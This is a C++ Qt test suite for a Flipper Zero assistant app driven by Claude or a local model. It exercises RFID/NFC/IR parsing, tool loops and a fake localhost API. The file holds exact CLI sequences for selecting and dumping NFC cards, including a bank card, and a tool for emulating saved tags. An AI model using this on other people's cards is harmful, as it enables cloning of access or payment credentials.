#include <QBuffer>
#include <QDir>
#include <QFile>
#include <QJsonDocument>
#include <QSignalSpy>
#include <QTcpServer>
#include <QTcpSocket>
#include <QTemporaryDir>
#include <QtTest>

#include "analysis.h"
#include "backend.h"
#include "brain.h"
#include "captures.h"
#include "chirp.h"
#include "flipper.h"
#include "lcd.h"
#include "notes.h"
#include "sandbox.h"
#include "theme.h"
#include "translator.h"
#include "voice.h"
#include "wake.h"

// Stands in for the Flipper's serial port: answers each command the way the
// CLI does, with the echo, the output, and the prompt. Commands that run
// until interrupted hold their output until Ctrl+C arrives.
class FakePort : public QIODevice {
    Q_OBJECT

public:
    QHash<QString, QString> replies;
    QStringList streaming; // commands that only end on Ctrl+C
    QStringList written;

    FakePort() { open(QIODevice::ReadWrite); }
    qint64 bytesAvailable() const override { return m_pending.size() + QIODevice::bytesAvailable(); }

protected:
    qint64 readData(char *data, qint64 size) override {
        const QByteArray chunk = m_pending.left(size);
        memcpy(data, chunk.constData(), chunk.size());
        m_pending.remove(0, chunk.size());
        return chunk.size();
    }
    qint64 writeData(const char *data, qint64 size) override {
        const QByteArray bytes(data, size);
        if (m_rpc) {
            // Binary from here: a start-stream request gets a frame back,
            // a stop request returns the port to the CLI.
            if (bytes.size() > 1000) {
                written << "<banner>"; // a frame for the virtual display
            } else if (bytes.size() < 3) {
                // Not a message: a Flipper in RPC ignores stray text.
            } else if (bytes == Flipper::rpcMessage(quint32(quint8(bytes[2])), 20)) {
                written << "<stream>";
                respondBytes(frameMessage(screen));
            } else if (bytes.startsWith(Flipper::rpcMessage(quint32(quint8(bytes[2])), 19))) {
                written << "<stop>";
                m_rpc = false;
            }
            return size;
        }
        if (bytes == "\x03") {
            written << "^C";
            m_typing = false;
            respond("\r\n>: ");
            return size;
        }
        if (m_typing) {
            // Text for a command that is waiting for it: echoed, no prompt.
            typed += bytes;
            respondBytes(bytes);
            return size;
        }
        const QString command = QString::fromUtf8(bytes).trimmed();
        written << command;
        m_typing = streaming.contains(command);
        if (command == "start_rpc_session") {
            m_rpc = true;
            respond("start_rpc_session\r\n");
            return size;
        }
        QString output = command + "\r\n" + replies.value(command);
        if (!streaming.contains(command))
            output += "\r\n>: ";
        respond(output);
        return size;
    }

public:
    QByteArray screen = QByteArray(1024, '\0');
    void startInRpc() { m_rpc = true; }
    QByteArray typed;

    // A PB.Main carrying a gui_screen_frame, as the Flipper frames it.
    static QByteArray frameMessage(const QByteArray &pixels) {
        const QByteArray frame = QByteArray::fromHex("0a8008") + pixels;                 // ScreenFrame.data
        const QByteArray main = QByteArray::fromHex("0801b2018308") + frame;             // command_id, field 22
        return QByteArray::fromHex("8908") + main;
    }

private:
    void respond(const QString &text) { respondBytes(text.toUtf8()); }
    void respondBytes(const QByteArray &bytes) {
        m_pending += bytes;
        QMetaObject::invokeMethod(this, &QIODevice::readyRead, Qt::QueuedConnection);
    }
    bool m_rpc = false;
    bool m_typing = false;
    QByteArray m_pending;
};

// Stands in for the Messages API: answers each POST with the next scripted
// body and keeps what it was sent.
class FakeClaude : public QTcpServer {
    Q_OBJECT

public:
    QList<QJsonObject> script;
    QList<QJsonObject> requests;
    QList<QByteArray> headers;
    // Answer as the real API does when asked to stream: server-sent events,
    // with tool input in pieces.
    bool stream = false;

    static QByteArray events(const QJsonObject &message) {
        QByteArray out;
        const auto send = [&out](const QJsonObject &event) {
            out += "event: " + event.value("type").toString().toUtf8() + "\ndata: "
                   + QJsonDocument(event).toJson(QJsonDocument::Compact) + "\n\n";
        };
        send({{"type", "message_start"}, {"message", QJsonObject{{"role", "assistant"}, {"content", QJsonArray()}}}});
        const QJsonArray content = message.value("content").toArray();
        for (int i = 0; i < content.size(); ++i) {
            QJsonObject block = content[i].toObject();
            const QString type = block.value("type").toString();
            QList<QJsonObject> deltas;
            if (type == "tool_use") {
                const QByteArray input = QJsonDocument(block.value("input").toObject()).toJson(QJsonDocument::Compact);
                block["input"] = QJsonObject();
                for (int at = 0; at < input.size(); at += 9)
                    deltas << QJsonObject{{"type", "input_json_delta"}, {"partial_json", QString::fromUtf8(input.mid(at, 9))}};
            } else if (type == "thinking") {
                deltas << QJsonObject{{"type", "signature_delta"}, {"signature", block.take("signature")}};
                block["signature"] = "";
            } else if (type == "text") {
                deltas << QJsonObject{{"type", "text_delta"}, {"text", block.take("text")}};
                block["text"] = "";
            }
            send({{"type", "content_block_start"}, {"index", i}, {"content_block", block}});
            for (const auto &delta : deltas)
                send({{"type", "content_block_delta"}, {"index", i}, {"delta", delta}});
            send({{"type", "content_block_stop"}, {"index", i}});
        }
        send({{"type", "message_delta"}, {"delta", QJsonObject{{"stop_reason", message.value("stop_reason")}}}});
        send({{"type", "message_stop"}});
        return out;
    }

    FakeClaude() {
        listen(QHostAddress::LocalHost);
        qputenv("ANTHROPIC_BASE_URL", "http://127.0.0.1:" + QByteArray::number(serverPort()));
        qputenv("ANTHROPIC_API_KEY", "test-key");
        connect(this, &QTcpServer::newConnection, this, [this] {
            QTcpSocket *socket = nextPendingConnection();
            auto *buffer = new QByteArray;
            connect(socket, &QTcpSocket::disconnected, socket, [socket, buffer] { delete buffer; socket->deleteLater(); });
            connect(socket, &QTcpSocket::readyRead, this, [this, socket, buffer] {
                *buffer += socket->readAll();
                const int split = buffer->indexOf("\r\n\r\n");
                if (split < 0)
                    return;
                const QByteArray head = buffer->left(split);
                const int at = head.toLower().indexOf("content-length:");
                const int length = head.mid(at + 15, head.indexOf('\r', at) - at - 15).trimmed().toInt();
                if (buffer->size() < split + 4 + length)
                    return;
                headers << head;
                requests << QJsonDocument::fromJson(buffer->mid(split + 4, length)).object();
                buffer->clear();
                const QJsonObject next = script.isEmpty() ? QJsonObject() : script.takeFirst();
                const QByteArray body = stream ? events(next) : QJsonDocument(next).toJson();
                socket->write(QByteArray("HTTP/1.1 200 OK\r\nContent-Type: ") + (stream ? "text/event-stream" : "application/json")
                              + "\r\nConnection: close\r\nContent-Length: "
                              + QByteArray::number(body.size()) + "\r\n\r\n" + body);
                socket->disconnectFromHost();
            });
        });
    }
    ~FakeClaude() override {
        qunsetenv("ANTHROPIC_BASE_URL");
        qunsetenv("ANTHROPIC_API_KEY");
    }

    static QJsonObject toolUse(const QString &id, const QString &name, const QJsonObject &input) {
        return {{"type", "tool_use"}, {"id", id}, {"name", name}, {"input", input}};
    }
    static QJsonObject message(const QJsonArray &content, const QString &stop) {
        return {{"role", "assistant"}, {"content", content}, {"stop_reason", stop}};
    }
};

class WexxyTests : public QObject {
    Q_OBJECT

private slots:
    // --- chirp voice ---

    void syllablesSplitOnVowelGroups()
    {
        QCOMPARE(Chirp::syllables("hello"), QStringList({"hell", "o"}));
        QCOMPARE(Chirp::syllables("string"), QStringList({"string"}));
        QCOMPARE(Chirp::syllables("dolphin"), QStringList({"dolph", "in"}));
        QCOMPARE(Chirp::syllables("ooh"), QStringList({"ooh"}));
        QVERIFY(Chirp::syllables("...").isEmpty());
    }

    void oneBlipPerSyllable()
    {
        const auto voice = Chirp::render("Hello there", "happy");
        QCOMPARE(voice.blips.size(), 4); // hell-o ther-e
        QCOMPARE(voice.blips[0].lengthMs, 60);
        QCOMPARE(voice.pcm.size() % 2, 0);
        QVERIFY(voice.durationMs > 4 * 60);
        // The bubble has typed the whole line by the last blip.
        QCOMPARE(voice.blips.last().revealChars, 11);
        QCOMPARE(voice.blips[1].revealChars, 5);
    }

    void punctuationRests()
    {
        const auto gap = [](const QString &line) {
            const auto voice = Chirp::render(line, "teaching");
            return voice.blips[1].startMs - (voice.blips[0].startMs + voice.blips[0].lengthMs);
        };
        const int plain = gap("ba ba");
        QCOMPARE(gap("ba, ba") - plain, 120 - 45);
        QCOMPARE(gap("ba. ba") - plain, 250 - 45);
        QCOMPARE(gap("ba! ba"), gap("ba. ba"));
    }

    void questionBendsTheLastSyllableUp()
    {
        const auto voice = Chirp::render("Is it a tag?", "happy");
        QCOMPARE(voice.blips.last().bendSemitones, 4.0);
        for (int i = 0; i < voice.blips.size() - 1; ++i)
            QCOMPARE(voice.blips[i].bendSemitones, 0.0);
    }

    void sameWordSameSound()
    {
        const auto first = Chirp::render("EM4100 tag", "excited");
        const auto second = Chirp::render("EM4100 tag", "excited");
        QCOMPARE(first.pcm, second.pcm);
        // Pitch stays within three semitones of the mood's base, plus the
        // excited rise.
        QVERIFY(first.blips[0].hz >= 1760 * std::pow(2.0, -3.0 / 12) - 0.01);
        QVERIFY(first.blips[0].hz <= 1760 * std::pow(2.0, 3.0 / 12) + 0.01);
    }

    void moodsShapeTheVoice()
    {
        QCOMPARE(Chirp::render("Let me think about that", "thinking").blips.size(), 1);
        const auto proud = Chirp::render("Yes", "proud");
        QCOMPARE(proud.blips.size(), 1 + 3); // the word, then the arpeggio
        QVERIFY(Chirp::render("", "happy").pcm.isEmpty());

        QString longLine;
        for (int i = 0; i < 60; ++i)
            longLine += "ba ";
        const auto capped = Chirp::render(longLine, "happy");
        QCOMPARE(capped.blips.size(), Chirp::MaxSyllables);
        QCOMPARE(capped.blips.last().revealChars, longLine.size());
    }

    // --- analysis ---

    void em4100RoundTrips()
    {
        const QByteArray data = QByteArray::fromHex("1A00C0FFEE");
        const QString frame = Analysis::em4100Frame(data);
        QCOMPARE(frame.size(), 64);
        QVERIFY(frame.startsWith("111111111"));
        // First nibble 0x1 = 0001, odd number of ones, so its parity is 1.
        QCOMPARE(frame.mid(9, 5), QString("00011"));

        QByteArray decoded;
        QVERIFY(Analysis::em4100Decode(frame, &decoded));
        QCOMPARE(decoded, data);

        QString corrupt = frame;
        corrupt[20] = corrupt[20] == '1' ? '0' : '1';
        QVERIFY(!Analysis::em4100Decode(corrupt, nullptr));
    }

    void rfidReadBecomesFacts()
    {
        const QJsonObject facts = Analysis::parseRfidRead(
            "rfid read\r\nReading RFID...\r\nPress Ctrl+C to abort\r\nEM4100 1A00C0FFEE\r\n");
        QCOMPARE(facts.value("protocol").toString(), QString("EM4100"));
        QCOMPARE(facts.value("raw_hex").toString(), QString("1A00C0FFEE"));
        const QJsonObject decoded = facts.value("decoded").toObject();
        QCOMPARE(decoded.value("customer_id").toString(), QString("1A"));
        QCOMPARE(decoded.value("card_id").toInt(), 12648430);
        QCOMPARE(decoded.value("card_id_hex").toString(), QString("00C0FFEE"));
        QCOMPARE(facts.value("bit_groups").toArray().size(), 13);

        QVERIFY(Analysis::parseRfidRead("rfid read\r\nReading RFID...\r\nPress Ctrl+C to abort\r\n").isEmpty());
        // A protocol we don't decode further still reports its raw bytes.
        const QJsonObject other = Analysis::parseRfidRead("H10301 0A1B2C\r\n");
        QCOMPARE(other.value("protocol").toString(), QString("H10301"));
        QVERIFY(!other.contains("decoded"));
    }

    void infraredPressBecomesFacts()
    {
        const QJsonObject facts = Analysis::parseIrReceive("ir rx\r\nReceiving INFRARED...\r\nNEC, A:0x04, C:0x08\r\n");
        QCOMPARE(facts.value("protocol").toString(), QString("NEC"));
        QCOMPARE(facts.value("decoded").toObject().value("command").toString(), QString("0x08"));
        QVERIFY(Analysis::parseIrReceive("Receiving INFRARED...").isEmpty());
    }

    // --- capture library ---

    void capturesAreStoredAndFound()
    {
        QTemporaryDir dir;
        Captures captures(dir.path());
        QVERIFY(captures.isOpen());
        const int rfid = captures.add(Analysis::lfrfid("EM4100", QByteArray::fromHex("1A00C0FFEE")));
        const int infrared = captures.add(Analysis::infrared("NEC", 4, 8));
        QVERIFY(rfid > 0 && infrared > rfid);

        QCOMPARE(captures.get(rfid).value("data").toObject().value("raw_hex").toString(), QString("1A00C0FFEE"));
        QVERIFY(captures.get(999).isEmpty());
        QCOMPARE(captures.search("").size(), 2);
        QCOMPARE(captures.search("EM4100").size(), 1);
        QCOMPARE(captures.search("EM4100").at(0).toObject().value("capture_id").toInt(), rfid);
        QCOMPARE(captures.search("nothing like this").size(), 0);
    }

    // --- brain ---

    void respondIsValidated()
    {
        QString error;
        QVERIFY(Brain::validateRespond({{"mood", "happy"}, {"line", "Hi!"}}, &error));
        QVERIFY(!Brain::validateRespond({{"mood", "grumpy"}, {"line", "Hi!"}}, &error));
        QVERIFY(!Brain::validateRespond({{"mood", "happy"}, {"line", "  "}}, &error));
        QVERIFY(!Brain::validateRespond({{"mood", "happy"}, {"line", QString(161, 'a')}}, &error));
        // Byte cards must point at a capture rather than carry typed bytes.
        const QJsonObject bits{{"type", "bits"}, {"title", "Frame"}};
        QVERIFY(!Brain::validateRespond({{"mood", "happy"}, {"line", "Hi!"}, {"cards", QJsonArray{bits}}}, &error));
        QVERIFY(error.contains("capture_id"));
    }

    void requestOffersRespondAndDropsTiers()
    {
        const QJsonArray tools{QJsonObject{{"name", "rfid_read"}, {"tier", "read"}, {"input_schema", QJsonObject()}}};
        const QJsonObject request = Brain::buildRequest("claude-opus-5-5", "system", tools, {});
        const QJsonArray offered = request.value("tools").toArray();
        QCOMPARE(offered.size(), 2);
        QVERIFY(!offered.at(0).toObject().contains("tier"));
        QCOMPARE(offered.at(1).toObject().value("name").toString(), QString("respond"));
        QVERIFY(!request.contains("tool_choice"));
        QVERIFY(!request.contains("temperature"));
    }

    void turnLoopsThroughToolsUntilRespond()
    {
        FakeClaude claude;
        claude.script << FakeClaude::message({QJsonObject{{"type", "thinking"}, {"thinking", ""}, {"signature", "sig"}},
                                              FakeClaude::toolUse("t1", "capture_search", {{"query", "EM4100"}})}, "tool_use")
                      << FakeClaude::message({FakeClaude::toolUse("t2", "respond", {{"mood", "excited"}, {"line", "Found it!"}})}, "tool_use");
        Brain brain;
        QJsonObject reply;
        connect(&brain, &Brain::responded, this, [&reply](const QJsonObject &input) { reply = input; });
        connect(&brain, &Brain::toolRequested, this, [&brain](const QString &id, const QString &name, const QJsonObject &) {
            QCOMPARE(name, QString("capture_search"));
            brain.provideToolResult(id, {{"ok", true}, {"data", QJsonObject{{"captures", QJsonArray()}}}});
        });
        brain.ask("what was that tag?", {}, "Flipper: not connected", "English");
        QTRY_VERIFY(!reply.isEmpty());
        QCOMPARE(reply.value("line").toString(), QString("Found it!"));
        QVERIFY(!brain.busy());

        QCOMPARE(claude.requests.size(), 2);
        QVERIFY(claude.headers[0].toLower().contains("x-api-key: test-key"));
        QCOMPARE(claude.requests[0].value("model").toString(), QString("claude-opus-5-5"));
        // The second request replays the assistant turn unchanged, thinking
        // block included, followed by the tool's result.
        const QJsonArray messages = claude.requests[1].value("messages").toArray();
        QCOMPARE(messages.size(), 3);
        QCOMPARE(messages[1].toObject().value("content").toArray()[0].toObject().value("signature").toString(), QString("sig"));
        const QJsonObject result = messages[2].toObject().value("content").toArray()[0].toObject();
        QCOMPARE(result.value("type").toString(), QString("tool_result"));
        QCOMPARE(result.value("tool_use_id").toString(), QString("t1"));
        QCOMPARE(result.value("is_error").toBool(), false);

        // The next turn starts from a history where respond was answered too.
        claude.script << FakeClaude::message({FakeClaude::toolUse("t3", "respond", {{"mood", "happy"}, {"line", "Sure."}})}, "tool_use");
        reply = {};
        brain.ask("thanks", {}, "Flipper: not connected", "English");
        QTRY_VERIFY(!reply.isEmpty());
        const QJsonArray later = claude.requests[2].value("messages").toArray();
        QCOMPARE(later.size(), 6);
        QCOMPARE(later[4].toObject().value("content").toArray()[0].toObject().value("tool_use_id").toString(), QString("t2"));
    }

    void streamedReplySpeaksBeforeItsCards()
    {
        QString mood, line;
        QVERIFY(!Brain::earlyLine("{\"mood\":\"happy\",\"line\":\"Almost th", &mood, &line));
        QVERIFY(Brain::earlyLine("{\"mood\":\"proud\",\"line\":\"It said \\\"hi\\\"!\",\"cards\":[{\"type\":\"kv\"", &mood, &line));
        QCOMPARE(mood, QString("proud"));
        QCOMPARE(line, QString("It said \"hi\"!"));
        QVERIFY(!Brain::earlyLine("{\"mood\":\"grumpy\",\"line\":\"No.\"}", &mood, &line));

        FakeClaude claude;
        claude.stream = true;
        const QJsonObject card{{"type", "note"}, {"title", "More"}, {"text", QString(400, 'x')}};
        claude.script << FakeClaude::message({QJsonObject{{"type", "thinking"}, {"thinking", ""}, {"signature", "sig"}},
                                              FakeClaude::toolUse("t1", "capture_search", {{"query", "fob"}})}, "tool_use")
                      << FakeClaude::message({FakeClaude::toolUse("t2", "respond", {{"mood", "excited"}, {"line", "Found it!"},
                                                                                    {"cards", QJsonArray{card}}})}, "tool_use");
        Brain brain;
        QJsonObject reply;
        QStringList order;
        connect(&brain, &Brain::lineReady, this, [&order](const QString &, const QString &line) { order << "line:" + line; });
        connect(&brain, &Brain::responded, this, [&](const QJsonObject &input) { reply = input; order << "reply"; });
        connect(&brain, &Brain::toolRequested, this, [&brain](const QString &id, const QString &, const QJsonObject &input) {
            QCOMPARE(input.value("query").toString(), QString("fob")); // rebuilt from its pieces
            brain.provideToolResult(id, {{"ok", true}});
        });
        brain.ask("where is my fob?", {}, "status", "English");
        QTRY_VERIFY(!reply.isEmpty());
        QCOMPARE(order, QStringList({"line:Found it!", "reply"}));
        QCOMPARE(reply.value("cards").toArray().size(), 1);
        QCOMPARE(claude.requests[0].value("stream").toBool(), true);
        // The thinking block went back whole, signature and all.
        QCOMPARE(claude.requests[1].value("messages").toArray()[1].toObject().value("content").toArray()[0]
                     .toObject().value("signature").toString(), QString("sig"));
    }

    void aPausedSearchIsContinued()
    {
        FakeClaude claude;
        const QJsonObject search{{"type", "server_tool_use"}, {"id", "s1"}, {"name", "web_search"}, {"input", QJsonObject{{"query", "em4100"}}}};
        claude.script << FakeClaude::message({search}, "pause_turn")
                      << FakeClaude::message({FakeClaude::toolUse("t1", "respond", {{"mood", "teaching"}, {"line", "Here."}})}, "tool_use");
        Brain brain;
        QJsonObject reply;
        connect(&brain, &Brain::responded, this, [&reply](const QJsonObject &input) { reply = input; });
        const QJsonArray tools{QJsonObject{{"type", "web_search_20260209"}, {"name", "web_search"}, {"max_uses", 3}}};
        brain.ask("look up em4100", tools, "status", "English");
        QTRY_VERIFY(!reply.isEmpty());
        QCOMPARE(claude.requests.size(), 2);
        // The server tool is passed through as given, and the paused turn is
        // sent back as it stood, with nothing added after it.
        QCOMPARE(claude.requests[0].value("tools").toArray()[0].toObject().value("type").toString(), QString("web_search_20260209"));
        const QJsonArray messages = claude.requests[1].value("messages").toArray();
        QCOMPARE(messages.size(), 2);
        QCOMPARE(messages[1].toObject().value("content").toArray()[0].toObject().value("type").toString(), QString("server_tool_use"));
    }

    void plainTextIsRetriedOnceThenConfused()
    {
        FakeClaude claude;
        const QJsonObject chatter = FakeClaude::message({QJsonObject{{"type", "text"}, {"text", "Hello!"}}}, "end_turn");
        claude.script << chatter << chatter;
        Brain brain;
        QString mood;
        connect(&brain, &Brain::failed, this, [&mood](const QString &failedMood, const QString &) { mood = failedMood; });
        brain.ask("hi", {}, "Flipper: not connected", "English");
        QTRY_COMPARE(mood, QString("confused"));
        QCOMPARE(claude.requests.size(), 2);
        QVERIFY(!brain.busy());

        // The failed turn left nothing behind, so the next one is clean.
        claude.script << FakeClaude::message({FakeClaude::toolUse("t1", "respond", {{"mood", "happy"}, {"line", "Hi!"}})}, "tool_use");
        bool responded = false;
        connect(&brain, &Brain::responded, this, [&responded] { responded = true; });
        brain.ask("hi again", {}, "Flipper: not connected", "English");
        QTRY_VERIFY(responded);
        QCOMPARE(claude.requests[2].value("messages").toArray().size(), 1);
    }

    void localRequestLeavesOutWhatOnlyClaudeKnows()
    {
        const QJsonArray tools{QJsonObject{{"name", "rfid_read"}, {"tier", "read"}, {"input_schema", QJsonObject()}},
                               QJsonObject{{"type", "web_search_20260209"}, {"name", "web_search"}, {"max_uses", 3}}};
        const QJsonObject request = Brain::buildRequest("gemma4:26b", "system", tools, {}, true);
        const QJsonArray offered = request.value("tools").toArray();
        QCOMPARE(offered.size(), 2);
        QCOMPARE(offered.at(0).toObject().value("name").toString(), QString("rfid_read"));
        QCOMPARE(offered.at(1).toObject().value("name").toString(), QString("respond"));
        QVERIFY(!offered.at(1).toObject().contains("eager_input_streaming"));
        QVERIFY(!request.contains("output_config"));
        QVERIFY(!request.contains("fallbacks"));
        QCOMPARE(request.value("model").toString(), QString("gemma4:26b"));
    }

    void localRepliesAreMended()
    {
        QString error;
        // A mood off the list, a card type off the list, a bytes card with
        // no capture behind it.
        QJsonObject fixed = Brain::repairRespond({{"mood", "playful"}, {"line", "Hi!"},
            {"cards", QJsonArray{QJsonObject{{"type", "info"}, {"rows", QJsonArray{QJsonArray{"a", "b"}}}},
                                 QJsonObject{{"type", "hex"}, {"title", "Bytes"}}}}});
        QVERIFY2(Brain::validateRespond(fixed, &error), qPrintable(error));
        QCOMPARE(fixed.value("mood").toString(), QString("happy"));
        QCOMPARE(fixed.value("cards").toArray().size(), 1);
        QCOMPARE(fixed.value("cards").toArray()[0].toObject().value("type").toString(), QString("table"));

        // A line that runs long is cut at a sentence and kept whole in a card.
        const QString longLine = "This is the first sentence of a reply. " + QString("And it goes on and on. ").repeated(10);
        fixed = Brain::repairRespond({{"mood", "teaching"}, {"line", longLine}});
        QVERIFY2(Brain::validateRespond(fixed, &error), qPrintable(error));
        QVERIFY(fixed.value("line").toString().endsWith("."));
        QCOMPARE(fixed.value("cards").toArray()[0].toObject().value("text").toString(), longLine.trimmed());

        // A good reply is left as it was.
        const QJsonObject good{{"mood", "proud"}, {"line", "Done."}};
        QCOMPARE(Brain::repairRespond(good), good);
    }

    void localModeTalksToTheOtherServerWithoutTheKey()
    {
        FakeClaude ollama;
        const QByteArray url = qgetenv("ANTHROPIC_BASE_URL");
        qputenv("ANTHROPIC_BASE_URL", "http://127.0.0.1:1"); // Claude is not to be asked
        qputenv("ANTHROPIC_API_KEY", "secret-key");
        Brain brain;
        brain.setLocal(true, QString::fromUtf8(url) + "/", "gemma4:26b");
        QVERIFY(brain.local());
        QCOMPARE(brain.model(), QString("gemma4:26b"));
        QVERIFY(brain.problem().isEmpty());
        // Switching asks the server what the model can do; let that land.
        QTRY_COMPARE(ollama.requests.size(), 1);

        // An off-list mood is mended, and plain text is shown, not failed.
        ollama.script << FakeClaude::message({FakeClaude::toolUse("t1", "respond", {{"mood", "playful"}, {"line", "Hi!"}})}, "tool_use")
                      << FakeClaude::message({QJsonObject{{"type", "text"}, {"text", "Just  talking."}}}, "end_turn");
        QList<QJsonObject> replies;
        connect(&brain, &Brain::responded, this, [&replies](const QJsonObject &input) { replies << input; });
        const QJsonArray tools{QJsonObject{{"type", "web_search_20260209"}, {"name", "web_search"}}};
        brain.ask("hi", tools, "Flipper: not connected", "English");
        QTRY_COMPARE(replies.size(), 1);
        QCOMPARE(replies[0].value("mood").toString(), QString("happy"));
        brain.ask("and?", tools, "Flipper: not connected", "English");
        QTRY_COMPARE(replies.size(), 2);
        QCOMPARE(replies[1].value("line").toString(), QString("Just talking."));

        QTRY_VERIFY(ollama.requests.size() >= 2);
        QList<QJsonObject> turns;
        for (const QJsonObject &request : ollama.requests)
            if (request.contains("messages"))
                turns << request; // the rest is the /api/show question
        QCOMPARE(turns.size(), 2);
        QCOMPARE(turns[0].value("model").toString(), QString("gemma4:26b"));
        QCOMPARE(turns[0].value("tools").toArray().size(), 1);
        QVERIFY(turns[0].value("system").toString().contains("local model"));
        for (const QByteArray &head : ollama.headers)
            QVERIFY(!head.contains("secret-key"));

        // Back to Claude: the conversation starts over with a recap, and a
        // key is wanted again.
        qunsetenv("ANTHROPIC_API_KEY");
        brain.setLocal(false, QString::fromUtf8(url), "gemma4:26b");
        QVERIFY(brain.problem().contains("ANTHROPIC_API_KEY"));
        qputenv("ANTHROPIC_BASE_URL", url);
        qputenv("ANTHROPIC_API_KEY", "test-key");
        ollama.script << FakeClaude::message({FakeClaude::toolUse("t2", "respond", {{"mood", "happy"}, {"line", "Back."}})}, "tool_use");
        brain.ask("still there?", {}, "", "English");
        QTRY_COMPARE(replies.size(), 3);
        const QJsonObject last = ollama.requests.last();
        QCOMPARE(last.value("messages").toArray().size(), 1);
        QVERIFY(last.value("messages").toArray()[0].toObject().value("content").toString().contains("Dolphin: Hi!"));
        QVERIFY(last.contains("output_config"));
    }

    void refusalAndMissingKeyAreSaidPlainly()
    {
        {
            FakeClaude claude;
            claude.script << FakeClaude::message({}, "refusal");
            Brain brain;
            QString mood;
            connect(&brain, &Brain::failed, this, [&mood](const QString &failedMood, const QString &) { mood = failedMood; });
            brain.ask("hi", {}, "", "English");
            QTRY_COMPARE(mood, QString("worried"));
        }
        Brain brain;
        QVERIFY(brain.problem().contains("ANTHROPIC_API_KEY"));
        QString message;
        connect(&brain, &Brain::failed, this, [&message](const QString &, const QString &text) { message = text; });
        brain.ask("hi", {}, "", "English");
        QCOMPARE(message, brain.problem());
    }

    // --- Flipper ---

    void flipperOffersOnlyWhatItsHelpLists()
    {
        Flipper flipper(false);
        QVERIFY(flipper.tools().isEmpty());

        auto *port = new FakePort;
        port->replies["help"] = "Available commands:\r\nhelp  info  rfid  storage";
        port->replies["info device"] = "hardware_name : Tester\r\nfirmware_version : 1.3.4";
        port->replies["info power"] = "charge_level : 82\r\ncharge_state : charging";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_COMPARE(flipper.firmware(), QString("1.3.4"));
        QTRY_COMPARE(flipper.battery(), 82);

        QStringList names;
        for (const auto &tool : flipper.tools()) {
            names << tool.toObject().value("name").toString();
            // With no `loader`, `input` or `ir` in this help, nothing that
            // drives the Flipper is on offer, bar acting as a saved tag.
            QCOMPARE(tool.toObject().value("tier").toString(),
                     QString(names.last() == "emulate_saved" ? "control" : "read"));
        }
        QCOMPARE(names, QStringList({"flipper_status", "rfid_read", "list_files", "survey_files", "pull_file",
                                    "emulate_saved", "look_at_screen"}));
    }

    void rfidReadStopsTheCommandAndReturnsFacts()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info rfid ir";
        port->replies["rfid read"] = "Reading RFID...\r\nPress Ctrl+C to abort\r\nEM4100 1A00C0FFEE\r\n";
        port->streaming << "rfid read";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());

        QJsonObject result;
        flipper.call("rfid_read", {}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QVERIFY(result.value("ok").toBool());
        QCOMPARE(result.value("data").toObject().value("protocol").toString(), QString("EM4100"));
        QVERIFY(port->written.contains("^C"));
    }

    void nfcCardIsSelectedDumpedAndCleanedUp()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        const QString path = "/ext/apps_data/wexxy/nfc-read.nfc";
        const QString probe = "raw -p 14a -s -c -d 3000";
        const QByteArray file = "Filetype: Flipper NFC device\nVersion: 4\nDevice type: NTAG/Ultralight\n"
                                "UID: 04 A1 B2 C3 D4 E5 80\nATQA: 00 44\nSAK: 00\nPage 0: 04 A1 B2 9F\n";
        port->replies["help"] = "help info nfc storage led";
        port->replies["nfc"] = "Welcome to NFC Command Line Interface!\r\n[\x1b[32mnfc\x1b[0m]";
        port->replies[probe] = "UID: 04 A1 B2 C3 D4 E5 80  ATQA: 4400 SAK: 00\r\nTx: 30 00 \r\nRx: 04 A1 B2 9F ";
        port->replies["dump -p mfu -f " + path + " -t 5000"] =
            "Dumping as \"Mifare Ultralight\"\r\nDump saved to '" + path + "'";
        port->replies["storage read " + path] = "Size: " + QString::number(file.size()) + "\r\n" + QString::fromUtf8(file);
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());
        flipper.setMirror(false);

        QStringList names;
        for (const auto &tool : flipper.tools())
            names << tool.toObject().value("name").toString();
        QVERIFY(names.contains("nfc_read"));

        QJsonObject result;
        flipper.call("nfc_read", {}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QVERIFY(result.value("ok").toBool());
        const QJsonObject data = result.value("data").toObject();
        QCOMPARE(data.value("kind").toString(), QString("nfc"));
        QCOMPARE(data.value("protocol").toString(), QString("NTAG/Ultralight"));
        QCOMPARE(data.value("uid").toString(), QString("04 A1 B2 C3 D4 E5 80"));
        QCOMPARE(data.value("raw_hex").toString(), QString("04A1B2C3D4E580"));
        QCOMPARE(data.value("atqa").toString(), QString("4400"));
        QVERIFY(data.value("file").toString().contains("Page 0"));

        // In and out of the nfc shell, the Flipper's light on while it
        // waits and green once it has the card, and no file left behind.
        // The dump is always told which protocol to read: left to scan for
        // itself it crashes the Flipper on some cards.
        QTRY_COMPARE(port->written.last(), QString("led g 0"));
        const QStringList sent = port->written.mid(port->written.indexOf("led b 255"));
        QCOMPARE(sent, QStringList({"led b 255", "nfc", probe, "dump -p mfu -f " + path + " -t 5000", "exit",
                                    "storage read " + path, "storage remove " + path, "led b 0", "led g 255", "led g 0"}));
        for (const QString &command : port->written)
            QVERIFY(!command.startsWith("scanner") && (!command.startsWith("dump") || command.contains(" -p ")));
    }

    void nfcCardsAreReadByWhatTheirSakSays()
    {
        QCOMPARE(Analysis::nfcDumpProtocol(0x00), QString("mfu"));
        QCOMPARE(Analysis::nfcDumpProtocol(0x08), QString("mfc"));
        QCOMPARE(Analysis::nfcDumpProtocol(0x18), QString("mfc"));
        QCOMPARE(Analysis::nfcDumpProtocol(0x28), QString("mfc"));
        QCOMPARE(Analysis::nfcDumpProtocol(0x20), QString("14_4a"));
        QVERIFY(Analysis::nfcDumpProtocol(0x04).isEmpty());
        QVERIFY(Analysis::parseNfcActivation("Tx: 30 00 \r\nError: \"No card\"").isEmpty());

        // A bank card: selected, read as plain ISO 14443-4, and when even
        // that fails the card's own facts still come back.
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info nfc storage";
        port->replies["nfc"] = "[nfc]";
        port->replies["raw -p 14a -s -c -d 3000"] = "UID: 5A 11 22 33  ATQA: 0400 SAK: 20\r\nTx: 30 00 ";
